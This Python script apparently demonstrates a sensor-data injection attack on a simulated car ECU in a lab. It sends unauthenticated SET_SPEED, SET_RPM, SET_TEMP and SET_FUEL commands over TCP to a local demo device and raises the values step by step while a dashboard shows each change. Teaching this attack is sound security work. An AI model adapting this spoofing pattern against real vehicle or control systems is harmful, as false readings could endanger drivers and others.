"""
╔════════════════════════════════════════════════════════════════╗
║  ATTACK 1: DATA INJECTION ATTACK                               ║
╚════════════════════════════════════════════════════════════════╝

This attack demonstrates unauthorized modification of ECU sensor values.
Watch the dashboard as each value changes progressively!
"""

import socket
import time

ECU_IP = "192.168.4.1"
ECU_PORT = 9999
DELAY = 2.5  # Seconds between each injection (visible on dashboard)


def print_banner():
    print("\n" + "=" * 60)
    print("   ATTACK 1: DATA INJECTION")
    print("   Target: {}:{}".format(ECU_IP, ECU_PORT))
    print("=" * 60)


def send_command(cmd):
    """Send a single command to the ECU"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((ECU_IP, ECU_PORT))
        sock.send((cmd + "\n").encode())
        time.sleep(0.2)
        response = sock.recv(1024).decode().strip()
        sock.close()
        return response
    except Exception as e:
        return "ERROR: " + str(e)


def run_attack():
    print_banner()

    # Test connection
    print("[*] Testing connection...")
    result = send_command("PING")
    if "PONG" not in result:
        print("[X] Cannot connect! Make sure you're on CAR_ECU_NET WiFi")
        return
    print("[OK] Connected to ECU\n")
    time.sleep(1)

    # Show current values
    print("[*] Current ECU values:")
    result = send_command("GET_DATA")
    print("    " + result + "\n")
    time.sleep(DELAY)

    # ===== PROGRESSIVE SPEED INJECTION =====
    print("=" * 50)
    print("PHASE 1: SPEED INJECTION")
    print("=" * 50)

    speeds = [60, 100, 140, 180, 220, 280]
    for speed in speeds:
        print("\n[INJECT] Setting speed to {} km/h...".format(speed))
        result = send_command("SET_SPEED:{}".format(speed))
        print("         Response: {}".format(result))
        time.sleep(DELAY)

    # ===== PROGRESSIVE RPM INJECTION =====
    print("\n" + "=" * 50)
    print("PHASE 2: RPM INJECTION")
    print("=" * 50)

    rpms = [2000, 4000, 6000, 7500, 9000]
    for rpm in rpms:
        print("\n[INJECT] Setting RPM to {}...".format(rpm))
        result = send_command("SET_RPM:{}".format(rpm))
        print("         Response: {}".format(result))
        time.sleep(DELAY)

    # ===== TEMPERATURE INJECTION =====
    print("\n" + "=" * 50)
    print("PHASE 3: TEMPERATURE INJECTION")
    print("=" * 50)

    temps = [50, 80, 100, 120, 150]
    for temp in temps:
        print("\n[INJECT] Setting temperature to {}C...".format(temp))
        result = send_command("SET_TEMP:{}".format(temp))
        print("         Response: {}".format(result))
        time.sleep(DELAY)

    # ===== FUEL INJECTION =====
    print("\n" + "=" * 50)
    print("PHASE 4: FUEL LEVEL MANIPULATION")
    print("=" * 50)

    fuels = [50, 25, 10, 0, 150]
    for fuel in fuels:
        print("\n[INJECT] Setting fuel to {}%...".format(fuel))
        result = send_command("SET_FUEL:{}".format(fuel))
        print("         Response: {}".format(result))
        time.sleep(DELAY)

    # ===== FINAL =====
    print("\n" + "=" * 50)
    print("ATTACK COMPLETE!")
    print("=" * 50)
    print("\nFinal ECU state:")
    result = send_command("GET_DATA")
    print("    " + result)


if __name__ == "__main__":
    input("Press ENTER to start the injection attack...")
    run_attack()
    input("\nPress ENTER to exit...")
